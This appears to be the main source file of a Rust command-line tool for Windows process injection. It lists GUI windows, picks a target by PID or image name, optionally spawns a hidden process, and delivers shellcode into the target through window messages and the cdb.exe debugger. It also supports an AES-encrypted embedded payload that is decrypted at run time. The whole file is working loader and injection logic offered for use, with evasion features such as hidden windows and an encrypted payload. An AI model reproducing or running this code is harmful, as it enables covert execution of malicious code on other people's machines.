mod cdb;
pub mod inject;
pub mod message;
pub mod spawn;
pub mod thread_enum;
pub mod window_enum;
pub mod embed_shellcode;

use crate::inject::execute_shellcode;
use crate::message::send_message;
use crate::window_enum::{GUIWindow, enum_top_level_windows_proc};
use std::error::Error;
use std::ffi::c_void;
use std::fs::File;
use std::io::Read;
use widestring::U16CString;

use crate::spawn::start_hidden_process;
use clap::{Args, Parser, Subcommand};
use std::path::PathBuf;
use windows::Win32::Foundation::{HWND, LPARAM};
use windows::Win32::System::Threading::Sleep;
use windows::Win32::UI::WindowsAndMessaging::EnumWindows;
use crate::embed_shellcode::{shellcode_decrypt, AES_CIPHERTEXT, AES_KEY, AES_IV};


//const RAW_DATA: [u8; 8] = [0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC];

#[derive(Parser, Debug)]
#[command(author, version, about, long_about = None)]
struct Cli {
    #[command(subcommand)]
    command: Command,
}

#[derive(Subcommand, Debug)]
enum Command {
    /// List available target processes
    List,

    /// Run against a target process
    Run(RunArgs),

    /// Spawn a hidden Window
    Spawn(SpawnArgs),
}

#[derive(Args, Debug)]
struct RunArgs {
    #[command(flatten)]
    target: Target,

    /// Shellcode file
    #[arg(
        short,
        long,
        value_name = "FILE",
        required_unless_present = "embedded",
        conflicts_with = "embedded"
    )]
    shellcode: Option<PathBuf>,

    /// Path to cdb.exe
    #[arg(short, long, value_name = "FILE")]
    cdb_path: PathBuf,

    /// Use the embedded one
    #[arg(short, long, value_name = "BOOL")]
    embedded: bool,
}

#[derive(Args, Debug)]
struct SpawnArgs {
    /// Command to execute to spawn Window
    command: String,

    /// Source file
    #[arg(
        short,
        long,
        value_name = "FILE",
        required_unless_present = "embedded",
        conflicts_with = "embedded"
    )]
    shellcode: Option<PathBuf>,
    /// Path to cdb.exe
    #[arg(short, long, value_name = "FILE")]
    cdb_path: PathBuf,

    /// Use the embedded one
    #[arg(short, long, value_name = "BOOL")]
    embedded: bool,
}

#[derive(Args, Debug)]
#[group(required = true, multiple = false)]
struct Target {
    /// Process ID
    #[arg(short, long)]
    pid: Option<u32>,

    /// Image name (e.g. notepad.exe)
    #[arg(short = 'i', long = "image")]
    image_name: Option<String>,
}

#[derive(Debug, PartialEq)]
enum TargetSel {
    Pid(u32),
    Image(String),
}

impl From<Target> for TargetSel {
    fn from(t: Target) -> Self {
        match (t.pid, t.image_name) {
            (Some(pid), None) => TargetSel::Pid(pid),
            (None, Some(name)) => TargetSel::Image(name),
            _ => unreachable!("Only one of --pid / --image can be passed"),
        }
    }
}

enum FindBy<'a> {
    ProcessId(u32),
    ImageName(&'a String),
}

fn lookup_process<'a>(window_list: &'a [GUIWindow], find_by: FindBy) -> Option<&'a GUIWindow> {
    window_list.iter().find(|window: &&GUIWindow| match &find_by {
        FindBy::ProcessId(id) => window.process_id == *id,
        FindBy::ImageName(image_name) => {
            window.process_name.to_lowercase() == image_name.to_lowercase()
        }
    })
}

unsafe fn get_targets() -> Vec<GUIWindow> {
    let mut windows: Vec<GUIWindow> = Vec::new();

    unsafe {
        let _ = EnumWindows(
            Some(enum_top_level_windows_proc),
            LPARAM(&mut windows as *mut Vec<GUIWindow> as isize),
        );
    }
    windows
}

fn list_targets() {
    let windows_list: std::vec::IntoIter<GUIWindow> = unsafe { get_targets().into_iter() };
    for window in windows_list {
        println!(
            "Process: {} (PID: {})",
            window.process_name, window.process_id
        );
        println!("WINDOW TITLE: {}", window.window_title);
        println!("-> HWND: {:#08X}", window.hwnd);
        println!("--------------------------------------------------");
    }
}

fn dump_hex_data(buffer: &mut &[u8]) {
    println!();
    for chunk in buffer.chunks(16) {
        // Hex column
        for j in 0..16 {
            match chunk.get(j) {
                Some(b) => print!("{:02X} ", b),
                None => print!("   "),
            }
        }

        print!(" ");

        // ASCII column: printable bytes as-is, everything else as '.'
        for &b in chunk {
            let c = if (0x20..=0x7E).contains(&b) {
                b as char
            } else {
                '.'
            };
            print!("{}", c);
        }

        println!();
    }
    println!();
}

fn main() -> Result<(), Box<dyn Error>> {
    let cli: Cli = Cli::parse();
    //let windows = unsafe { get_targets() };

    match cli.command {
        Command::List => list_targets(),
        Command::Run(args) => run(
            args.target.into(),
            args.shellcode.as_deref(),
            args.cdb_path,
            args.embedded,
        )?,
        Command::Spawn(args) => spawn(args.command, args.shellcode.as_deref(), args.cdb_path, args.embedded)?,
    }
    Ok(())
}

fn run(
    target: TargetSel,
    shellcode: Option<&std::path::Path>,
    cdb_path: PathBuf,
    embedded: bool,
) -> Result<(), Box<dyn Error>> {
    let windows_list: Vec<GUIWindow> = unsafe { get_targets() };
    let window: &GUIWindow = match &target {
        TargetSel::Pid(pid) => {
            let Some(window) = lookup_process(&windows_list, FindBy::ProcessId(*pid)) else {
                return Err(format!("no process with PID {pid}").into());
            };
            println!("[DEBUG] Target PID {pid}");
            window
        }
        TargetSel::Image(name) => {
            let Some(window) = lookup_process(&windows_list, FindBy::ImageName(&name.clone()))
            else {
                return Err(format!("no process named {name}").into());
            };
            println!("[DEBUG] Found {name} with PID {}", window.process_id);
            window
        }
    };

    let cdb: U16CString = U16CString::from_os_str(cdb_path.as_os_str())
        .map_err(|e: widestring::error::ContainsNul<u16>| format!("Failed to parse to UTF-16 cdb_path: {e}"))?;

    let mut shellcode_buff: Vec<u8> = Vec::<u8>::new();

    if !embedded && shellcode.is_some() {
        println!("[DEBUG] Shellcode file: {}", shellcode.unwrap().display());

        // Kinda wonky but i was tired and wanted to test
        File::open(shellcode.unwrap())?.read_to_end(shellcode_buff.as_mut())?;
        let mut input = String::new();

        println!("Print hex of the shellcode ? [Y/N]");
        std::io::stdin().read_line(&mut input).unwrap();
        if input.trim() == "Y" || input.trim() == "y" {
            dump_hex_data(&mut shellcode_buff.as_slice());
        } else {
            println!("Skipping print of the shellcode")
        }

        send_message(HWND(window.hwnd as *mut c_void), &mut shellcode_buff);

        if !execute_shellcode(window.process_id, &mut shellcode_buff, cdb) {
            return Err("shellcode execution failed".into());
        }
        println!("[+] Execution finished, shellcode run may take sometime, grab a red bull");
        Ok(())
    } else {
        println!("[DEBUG] Using embedded shellcode");
        let mut shellcode_buff: Vec<u8> = shellcode_decrypt(&AES_CIPHERTEXT, &AES_KEY, &AES_IV);

        let mut input = String::new();

        println!("Print hex of the shellcode ? [Y/N]");
        std::io::stdin().read_line(&mut input).unwrap();
        if input.trim() == "Y" || input.trim() == "y" {
            dump_hex_data(&mut shellcode_buff.as_slice());
        } else {
            println!("Skipping print of the shellcode")
        }

        send_message(HWND(window.hwnd as *mut c_void), &mut shellcode_buff);

        if !execute_shellcode(window.process_id, &mut shellcode_buff, cdb) {
            return Err("shellcode execution failed".into());
        }
        println!("[+] Execution finished, shellcode run may take sometime, grab a red bull");
        Ok(())
    }
}

fn spawn(
    command: String,
    shellcode: Option<&std::path::Path>,
    cdb_path: PathBuf,
    embedded: bool,
) -> Result<(), Box<dyn Error>> {
    // Starting hidden process based on give command ex: "regedit.exe"
    let pid =
        start_hidden_process(&command).map_err(|e| format!("failed to start process: {e}"))?;

    // The windows only exist some time after CreateProcess returns, so poll for them
    let mut windows_list: Vec<GUIWindow> = unsafe { get_targets() };
    for _ in 0..50 {
        if lookup_process(&windows_list, FindBy::ProcessId(pid)).is_some() {
            break;
        }
        unsafe { Sleep(200) };
        windows_list = unsafe { get_targets() };
    }

    let Some(window) = lookup_process(&windows_list, FindBy::ProcessId(pid)) else {
        return Err(format!("no window of PID {pid} showed up").into());
    };
    let cdb: U16CString = U16CString::from_os_str(cdb_path.as_os_str())
        .map_err(|e| format!("Failed to parse to UTF-16 cdb_path: {e}"))?;

    let mut shellcode_buff: Vec<u8> = Vec::<u8>::new();

    if !embedded && shellcode.is_some() {
        println!("[DEBUG] Shellcode file: {}", shellcode.unwrap().display());

        File::open(shellcode.unwrap())?.read_to_end(shellcode_buff.as_mut())?;

        let mut input = String::new();

        println!("Print hex of the shellcode ? [Y/N]");
        std::io::stdin().read_line(&mut input).unwrap();
        if input.trim() == "Y" || input.trim() == "y" {
            dump_hex_data(&mut shellcode_buff.as_slice());
        } else {
            println!("Skipping print of the shellcode")
        }

        send_message(
            HWND(window.hwnd as *mut c_void),
            &mut shellcode_buff,
        );

        if !execute_shellcode(window.process_id, &mut shellcode_buff, cdb) {
            return Err("shellcode execution failed".into());
        }
        println!("[+] Execution finished, shellcode run may take sometime, grab a red bull");
        Ok(())
    } else {
        println!("[DEBUG] Using embedded shellcode");
        let mut shellcode_buff: Vec<u8> = shellcode_decrypt(&AES_CIPHERTEXT, &AES_KEY, &AES_IV);

        let mut input = String::new();

        println!("Print hex of the shellcode ? [Y/N]");
        std::io::stdin().read_line(&mut input).unwrap();
        if input.trim() == "Y" || input.trim() == "y" {
            dump_hex_data(&mut shellcode_buff.as_slice());
        } else {
            println!("Skipping print of the shellcode")
        }

        send_message(
            HWND(window.hwnd as *mut c_void),
            &mut shellcode_buff,
        );

        if !execute_shellcode(window.process_id, &mut shellcode_buff, cdb) {
            return Err("shellcode execution failed".into());
        }
        println!("[+] Execution finished, shellcode run may take sometime, grab a red bull");
        Ok(())
    }
}
